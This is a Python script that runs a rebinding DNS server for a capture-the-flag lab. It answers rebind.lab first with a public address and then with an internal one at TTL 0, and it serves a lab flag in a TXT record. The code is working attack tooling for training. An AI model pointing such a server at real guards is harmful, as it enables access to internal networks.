#!/usr/bin/env python3
"""恶意权威 DNS 服务器 —— DNS rebinding 的核心。

设计要点（块状说明，先读这里再看代码）：
1. 只处理 A 记录和 TXT 记录，其他类型返回 NXDOMAIN。这是最小实现，够用。
2. 对 rebind.lab 的 A 查询做「按次数切换」：第 1 次返回公网地址 203.0.113.10，
   第 2 次及以后返回内网地址 10.88.5.20。TTL 固定为 0，不给客户端缓存的机会。
3. 计数是「每个名字独立」的，a.rebind.lab / b.rebind.lab 各算各的，方便关卡隔离。
4. HTTP 控制口 19581 提供 /reset、/state、/count?name=，让 PoC 能在每关前清状态。
   没有这个reset，重放时状态会串，验证脚本会假阳性。

DNS 报文手工拼，不装 dnslib —— 靶场脚本统一 stdlib 零依赖。
"""

import json
import socket
import socketserver
import struct
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

UDP_PORT = 53
HTTP_PORT = 19581

# rebind.lab 第 1 次解析得到的公网地址。
# 坑：别用 203.0.113.10（TEST-NET-3），ipaddress.is_reserved() 会判 True，
# 守卫自己就把它拦了，根本走不到第二次解析 —— 靶场会假阴性。
PUBLIC_IP = "1.1.1.1"
# 第 2 次起切换到的内网目标（internal 容器）
INTERNAL_IP = "10.88.5.20"

# TXT 里藏 L1 flag，只有直接查 DNS 才拿得到
TXT_FLAG = "FLAG{dns_l1_txt_ttl0_2026}"

# qname -> 累计查询次数
_state = {}
_lock = threading.Lock()


def read_name(data: bytes, offset: int):
    """从 DNS 报文的 offset 处读出一个域名，返回 (域名字符串, 结束偏移)。

    查询报文里的 QNAME 是一串 label：每个 label 是 [长度][字节]，0 长度表示结束。
    这里不处理压缩指针（查询方不会压缩名字），收到指针就当结束。
    """
    labels = []
    while offset < len(data):
        length = data[offset]
        if length == 0:
            return ".".join(labels), offset + 1
        if length & 0xC0 == 0xC0:  # 压缩指针，查询里不该出现
            return ".".join(labels), offset + 2
        offset += 1
        labels.append(data[offset:offset + length].decode("ascii", "replace"))
        offset += length
    return ".".join(labels), offset


def encode_name(name: str) -> bytes:
    """把 rebind.lab 这种字符串编码成 DNS 的 label 格式。"""
    out = b""
    for label in name.rstrip(".").split("."):
        raw = label.encode("ascii")
        out += bytes([len(raw)]) + raw
    return out + b"\x00"


def bump(name: str) -> int:
    """给某个名字的查询次数加一，返回加一后的值。加锁，UDP 是多线程的。"""
    with _lock:
        _state[name] = _state.get(name, 0) + 1
        return _state[name]


def answer_for(name: str, qtype: int, count: int):
    """根据名字、查询类型、第几次查询，决定应答的 RDATA 和 TTL。"""
    lower = name.lower().rstrip(".")

    if qtype == 16:  # TXT
        if lower == "rebind.lab" or lower.endswith(".rebind.lab"):
            return 16, TXT_FLAG.encode("ascii"), 0
        return None

    if qtype == 1:  # A
        if lower == "rebind.lab" or lower.endswith(".rebind.lab"):
            # 关键：第 1 次公网，第 2 次起内网，TTL=0
            ip = PUBLIC_IP if count == 1 else INTERNAL_IP
            return 1, socket.inet_aton(ip), 0
        if lower == "static.lab":
            # 对照组：永远公网，用来证明「不是所有域名都能打」
            return 1, socket.inet_aton(PUBLIC_IP), 300
        if lower == "internal.lab":
            # 对照组：永远内网，用来证明「直接给内网域名会被守卫拦」
            return 1, socket.inet_aton(INTERNAL_IP), 300
        return None

    return None


def build_response(data: bytes, qname: str, qtype: int, qclass: int,
                   question_end: int, ans):
    """拼一个 DNS 响应报文：头部 + 原样问题 + 一条答案。"""
    trans_id = data[:2]
    flags = struct.pack("!H", 0x8180)  # QR=1, RD 保留, RA=1, rcode=0
    if ans is None:
        header = trans_id + flags + struct.pack("!HHHH", 1, 0, 0, 0)
        return header + data[12:question_end]

    rtype, rdata, ttl = ans
    if rtype == 1:
        rdlength = 4
    else:
        rdlength = 1 + len(rdata)
        rdata = bytes([len(rdata)]) + rdata

    answer = (
        struct.pack("!H", 0xC00C)                  # NAME: 指向问题里的域名
        + struct.pack("!HH", rtype, qclass)        # TYPE / CLASS
        + struct.pack("!I", ttl)                   # TTL —— rebinding 必须是 0
        + struct.pack("!H", rdlength)              # RDLENGTH
        + rdata
    )
    header = trans_id + flags + struct.pack("!HHHH", 1, 1, 0, 0)
    return header + data[12:question_end] + answer


class DNSHandler(socketserver.BaseRequestHandler):
    """UDP 请求处理：一问一答，无状态转发都不需要。"""

    def handle(self):
        data, sock = self.request
        if len(data) < 12:
            return
        qdcount = struct.unpack("!H", data[4:6])[0]
        if qdcount != 1:
            return

        qname, offset = read_name(data, 12)
        if offset + 4 > len(data):
            return
        qtype, qclass = struct.unpack("!HH", data[offset:offset + 4])
        question_end = offset + 4

        # TXT 查询不消耗 A 记录计数 —— L1 探测不能把 L3 的状态用掉
        count = bump(qname.lower()) if qtype == 1 else 0
        ans = answer_for(qname, qtype, count)
        sock.sendto(build_response(data, qname, qtype, qclass, question_end, ans),
                    self.client_address)
        print(f"[dns] {qname} type={qtype} #{count} -> {ans}", flush=True)


class ThreadedUDPServer(socketserver.ThreadingUDPServer):
    allow_reuse_address = True
    daemon_threads = True


class ControlHandler(BaseHTTPRequestHandler):
    """HTTP 控制口：给验证脚本一个清状态 / 读状态的入口。"""

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)

        if path == "/reset":
            with _lock:
                if "name" in qs:
                    _state.pop(qs["name"][0].lower(), None)
                else:
                    _state.clear()
            body = json.dumps({"ok": True, "state": dict(_state)})
        elif path == "/state":
            body = json.dumps(dict(_state))
        elif path == "/bump":
            # 手动推进某名字的计数，讲 TTL 时用来做对照
            name = qs.get("name", ["rebind.lab"])[0].lower()
            body = json.dumps({"name": name, "count": bump(name)})
        else:
            self.send_error(404)
            return

        raw = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def log_message(self, fmt, *args):
        print("[http] " + (fmt % args), flush=True)


def main():
    udp = ThreadedUDPServer(("0.0.0.0", UDP_PORT), DNSHandler)
    threading.Thread(target=udp.serve_forever, daemon=True).start()
    print(f"[dns] UDP {UDP_PORT} ready", flush=True)

    httpd = ThreadingHTTPServer(("0.0.0.0", HTTP_PORT), ControlHandler)
    print(f"[dns] HTTP {HTTP_PORT} ready", flush=True)
    httpd.serve_forever()


if __name__ == "__main__":
    main()
